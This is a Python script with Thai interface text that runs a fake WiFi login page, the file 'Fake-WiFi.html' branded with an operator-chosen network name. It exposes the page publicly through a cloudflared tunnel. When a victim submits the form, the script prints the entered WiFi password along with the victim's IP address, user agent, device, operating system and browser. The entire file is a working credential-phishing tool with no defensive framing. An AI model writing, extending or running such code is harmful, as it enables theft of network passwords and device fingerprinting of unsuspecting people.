#!/usr/bin/env python3
from http.server import HTTPServer, BaseHTTPRequestHandler
from user_agents import parse
import urllib.parse
import subprocess
import threading
import os
import subprocess
import re
import time

os.system("clear")
print("\033[92m🚀 กำลังเริ่มเซิฟเวอร์...\033[0m")
time.sleep(3)
os.system("clear")
print("\033[92m[+]ผู้สร้าง Script_DEV\033[0m")
SSID = input("\033[93m[?]ชื่อ ไวไฟ(WiFi)📡 ของคุณ: \033[0m")


class LoginHandler(BaseHTTPRequestHandler):

    def do_GET(self):

        if self.path == "/":

            self.send_response(200)
            self.send_header("Content-type", "text/html")
            self.end_headers()

            with open("Fake-WiFi.html", "r", encoding="utf-8") as f:
                html = f.read()

            html = html.replace("{SSID}", SSID)

            self.wfile.write(html.encode("utf-8"))

        else:
            self.send_response(404)
            self.end_headers()


    def do_POST(self):

        if self.path == "/login":

            content_length = int(self.headers["Content-Length"])
            post_data = self.rfile.read(content_length)

            data = urllib.parse.parse_qs(post_data.decode())

            password = data.get("username", [""])[0]

            client_ip = self.client_address[0]
            user_agent = self.headers.get("User-Agent")

            print("\n========= มีคนเชื่อมต่อ =========")
            print("🌐 ไอพี:", client_ip)
            print("📱 User-Agent:", user_agent)

            ua = parse(user_agent)

            print("📟 อุปกรณ์:", ua.device.family)
            print("💻 ระบบ:", ua.os.family)
            print("🌍 เบราว์เซอร์:", ua.browser.family)
            print("🛜 ชื่อ ไวไฟ(WiFi):", SSID)
            print("🔑 รหัส ไวไฟ(WiFi):", password)
            print("================================\n")

            self.send_response(200)
            self.send_header("Content-type", "text/html")
            self.end_headers()

            self.wfile.write("เชื่อมต่อสำเร็จ".encode("utf-8"))



def start_cloudflare():

    print("🔗 กำลังสร้างลิ้งค์ ...")

    process = subprocess.Popen(
        ["cloudflared","tunnel","--url","http://0.0.0.0:8000"],
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        text=True
    )

    for line in process.stdout:

        url = re.search(r"https://[-0-9a-z]+\.trycloudflare\.com", line)

        if url:
            print("\n🌍 ลิ้งค์ของคุณ:")
            print(url.group(0))
            break

server = HTTPServer(("0.0.0.0", 8000), LoginHandler)

threading.Thread(target=start_cloudflare).start()

print("📡 Server เริ่มทำงาน")
print("🌐 http://0.0.0.0:8000\n")

server.serve_forever()
